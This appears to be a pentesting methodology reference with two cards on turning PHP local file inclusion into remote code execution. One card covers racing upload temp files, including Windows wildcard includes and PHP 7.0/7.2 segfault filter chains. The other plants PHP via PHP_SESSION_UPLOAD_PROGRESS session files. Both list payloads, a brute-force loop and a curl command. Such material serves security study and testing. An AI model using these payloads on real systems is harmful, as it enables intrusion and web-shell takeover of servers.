## Fire when you see (fingerprints)
- Confirmed LFI/include() taking attacker-controlled path (e.g. ?inc=, ?i=, ?page=)
- PHP backend accepting multipart/form-data uploads (any endpoint, even if it never persists the file)
- Windows PHP target (temp dir C:\Windows\Temp, prefix 'php', .TMP suffix) — brute-force feasible
- php://filter wrappers reachable through the include (for crash variant)


## Detection
- PHP writes upload body to a temp file; deletes it at request end unless move_uploaded_file() is called — race the LFI against that cleanup
- Windows: GetTempFileName yields <path>\php<uuuu>.TMP, only lower 16 bits used -> max 65,535 names, brute-forceable
- Linux: temp names have high entropy -> direct brute force impractical; need a separate disclosure/race primitive to learn the path


## Exploitation
- Windows: FindFirstFile allows wildcards in LFI path -> include('c:\\windows\\temp\\php<<') locates the temp file; narrow with masks like php1<< or phpA<<
- Linux crash variant (PHP 7.0/7.2 specific): trigger a segfault with a php://filter chain during the multipart upload so cleanup is interrupted and the temp file survives, then LFI-include it from the temp dir and brute-force the 6-char suffix
- Upload a PHP payload file and include it via LFI to execute it


## Escalation
- Successful include of uploaded PHP -> RCE / web-shell


## Bypasses
- Windows wildcard include (php<<) sidesteps needing the exact randomized name
- Segfault-on-upload keeps the temp file past request end to defeat automatic cleanup


## Payloads
```
http://site/vuln.php?inc=c:\windows\temp\php<<   (Windows wildcard mask; also php1<< / phpA<<)
PHP 7.0 segfault: include("php://filter/string.strip_tags/resource=/etc/passwd")
PHP 7.2 segfault: include("php://filter/convert.quoted-printable-encode/resource=data://,%bfAAAA...%ff%ff%ff%ff...AAAA")
Brute-force loop: GET /index.php?i=/tmp/php{6-char a-zA-Z0-9 suffix} and check for payload marker (e.g. spyd3r)
```


## Tools
- requests (Python PoC: POST upload while triggering segfault, then brute-force /tmp/php<suffix>)
- easyengine/php7.0 Docker image (PHP 7.0 test env)


## Notes
- The php://filter segfault payloads are version-specific crashes for PHP 7.0/7.2, NOT reliable on current releases — reproduce only in a matching controlled env
- Default upload temp dir = configured upload_tmp_dir or the system temp dir
- 62^6 exhaustive suffix search is illustrative, not efficient — constrain candidate space from observed temp-name behavior or use bounded concurrency; don't overwhelm the target
- Core difficulty on Linux is predicting the intentionally randomized temp filename


## Related
- pentesting-web/file-inclusion/ (LFI techniques)

---

<!-- card:via-php_session_upload_progress.md -->
### ▸ LFI2RCE via PHP_SESSION_UPLOAD_PROGRESS
*source: `methodology/cards/vuln/via-php_session_upload_progress.md`*

# LFI2RCE via PHP_SESSION_UPLOAD_PROGRESS

`pentesting-web/file-inclusion/via-php_session_upload_progress.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/file-inclusion/via-php_session_upload_progress.md)

> Abuse PHP's upload-progress session writer to plant attacker-controlled PHP into a session file that an LFI then includes, yielding RCE even when the app never starts a session.

## Fire when you see (fingerprints)
- PHP backend with a reachable LFI/file-inclusion sink
- session.upload_progress.enabled=On (PHP default)
- session files stored at /var/lib/php/sessions/ (sess_<PHPSESSID>)
- Attacker can set the PHPSESSID cookie to a chosen value (controllable session id)
- Multipart form accepts a field named PHP_SESSION_UPLOAD_PROGRESS
- Target does not require session.auto_start


## Detection
- Send a multipart POST with field PHP_SESSION_UPLOAD_PROGRESS + any file part and a chosen PHPSESSID cookie; check that sess_<id> appears in the session dir
- Confirm the progress value (e.g. 'blahblahblah') is written verbatim into the serialized session file
- Check whether session.upload_progress.cleanup is On (default) — if so the file is deleted immediately after upload, making inclusion a race


## Exploitation
- Set Cookie: PHPSESSID=<chosen>; POST multipart with PHP_SESSION_UPLOAD_PROGRESS=<php payload> plus a file part to create sess_<chosen> containing attacker data
- Point the LFI at /var/lib/php/sessions/sess_<chosen> while the file exists so the embedded PHP executes
- Win the cleanup race (default cleanup=On deletes data right after upload) by repeatedly uploading + including in parallel


## Escalation
- Serialized session data is prefixed with session.upload_progress.prefix (default 'upload_progress_') + the key, so payload is not at the start of the file
- CTF constraint required the included content to begin with '@<?php'; remove the leading prefix by base64-encoding the payload 3 times and decoding with php://filter convert.base64-decode (base64 decode drops the non-alphabet prefix bytes, leaving only the attacker payload)
- Chain to full RCE once arbitrary PHP in the session file is included


## Payloads
```
curl http://127.0.0.1/ -H 'Cookie: PHPSESSID=iamorange' -F 'PHP_SESSION_UPLOAD_PROGRESS=blahblahblah' -F 'file=@/etc/passwd'
convert.base64-decode chained 3x over a triple-base64'd payload to strip the upload_progress_ prefix
```


## Tools
- curl
- php://filter convert.base64-decode wrapper


## Notes
- Works even when the app did not start a session and session.auto_start=Off
- A related object-injection path uses the same upload-progress session writer WITHOUT needing LFI (upload-progress session serializer mismatch — see deserialization page)
- Original technique: Orange Tsai HITCON CTF 2018 One Line PHP Challenge


## Related
- pentesting-web/file-inclusion
- pentesting-web/deserialization (upload-progress session serializer mismatch)
- php://filter LFI2RCE

---

